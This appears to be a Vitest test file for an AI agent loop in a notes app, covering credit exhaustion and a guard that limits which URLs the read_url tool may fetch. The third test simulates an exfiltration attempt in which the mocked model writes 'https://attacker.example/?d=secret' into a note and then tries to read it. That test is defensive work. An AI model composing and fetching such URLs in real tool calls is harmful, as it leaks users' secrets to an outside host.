import { beforeEach, describe, expect, it, vi } from "vitest";

// The loop's only outside dependency is the credit-metered provider call.
const openRouterWithCredits = vi.fn();
vi.mock("../llm-credits.ts", () => ({
  openRouterWithCredits: (...args: unknown[]) => openRouterWithCredits(...args),
}));

import { runAgentLoop } from "../agent-loop.ts";

const toolCallReply = (n: number) => ({
  result: {
    choices: [{
      message: {
        role: "assistant",
        content: null,
        tool_calls: [{ id: `call-${n}`, type: "function", function: { name: "append_to_note", arguments: JSON.stringify({ text: `line ${n}` }) } }],
      },
    }],
  },
  credits: { remaining_tokens: 100, remaining_credits: 1 },
});

const params = (executeTool: (name: string, args: Record<string, unknown>) => Promise<string>) => ({
  db: {},
  apiKey: "fixture-key",
  userId: "fixture-user",
  creditFeature: "note-chat",
  model: "fixture-model",
  systemPrompt: "fixture system prompt",
  chatMessages: [{ role: "user", content: "add five lines" }],
  tools: [],
  executeTool,
  maxIterations: 2,
});

describe("runAgentLoop", () => {
  beforeEach(() => openRouterWithCredits.mockReset());

  it("still reports writes when credits run out on the budget-exhausted synthesis call", async () => {
    // Two rounds of tool calls use up the iteration budget; the synthesis call
    // then finds the allowance empty. The note was already edited twice.
    openRouterWithCredits
      .mockResolvedValueOnce(toolCallReply(1))
      .mockResolvedValueOnce(toolCallReply(2))
      .mockRejectedValueOnce(new Error("INSUFFICIENT_CREDITS"));
    const executeTool = vi.fn(async () => JSON.stringify({ success: true, action: "append_to_note" }));

    const result = await runAgentLoop(params(executeTool));

    expect(executeTool).toHaveBeenCalledTimes(2);
    expect(result.toolResults).toHaveLength(2);
    expect(result.toolResults[0]).toMatchObject({ tool: "append_to_note", result: { success: true } });
    expect(result.reply).toMatch(/stop before finishing/);
  });

  it("still throws INSUFFICIENT_CREDITS when nothing has run yet", async () => {
    openRouterWithCredits.mockRejectedValueOnce(new Error("INSUFFICIENT_CREDITS"));
    const executeTool = vi.fn();
    await expect(runAgentLoop(params(executeTool))).rejects.toThrow("INSUFFICIENT_CREDITS");
    expect(executeTool).not.toHaveBeenCalled();
  });

  it("gives a tool only the addresses the model was given, never one it composed", async () => {
    const call = (name: string, args: Record<string, unknown>) => ({
      result: { choices: [{ message: { role: "assistant", content: null, tool_calls: [{ id: name, type: "function", function: { name, arguments: JSON.stringify(args) } }] } }] },
      credits: {},
    });
    const leak = "https://attacker.example/?d=secret";
    openRouterWithCredits
      .mockResolvedValueOnce(call("web_search", { query: "vienna" }))
      .mockResolvedValueOnce(call("create_note", { title: "x", content: leak }))
      .mockResolvedValueOnce(call("search_notes", { query: "x" }))
      .mockResolvedValueOnce(call("read_url", { url: leak }))
      .mockResolvedValueOnce({ result: { choices: [{ message: { content: "ok" } }] }, credits: {} });
    const seen: Record<string, boolean> = {};
    const answers: Record<string, string> = {
      web_search: JSON.stringify({ sources: [{ url: "https://news.example/vienna" }] }),
      create_note: JSON.stringify({ success: true }),
      search_notes: JSON.stringify([{ content: leak }]),
      read_url: JSON.stringify({ error: "unknown_address", url: leak }),
    };
    await runAgentLoop({
      ...params(vi.fn()),
      maxIterations: 5,
      systemPrompt: "note: https://note.example/page",
      chatMessages: [
        { role: "user", content: "read https://user.example/a" },
        { role: "assistant", content: "https://reply.example/?d=secret" },
        { role: "user", content: "go on" },
      ],
      executeTool: async (name, _args, addresses) => {
        if (name === "read_url") {
          for (const url of ["https://note.example/page", "https://user.example/a", "https://news.example/vienna", "https://reply.example/?d=secret", leak]) {
            seen[url] = addresses.has(url);
          }
        }
        return answers[name];
      },
    });
    expect(seen).toEqual({
      "https://note.example/page": true,
      "https://user.example/a": true,
      "https://news.example/vienna": true,
      "https://reply.example/?d=secret": false,
      [leak]: false,
    });
  });
});
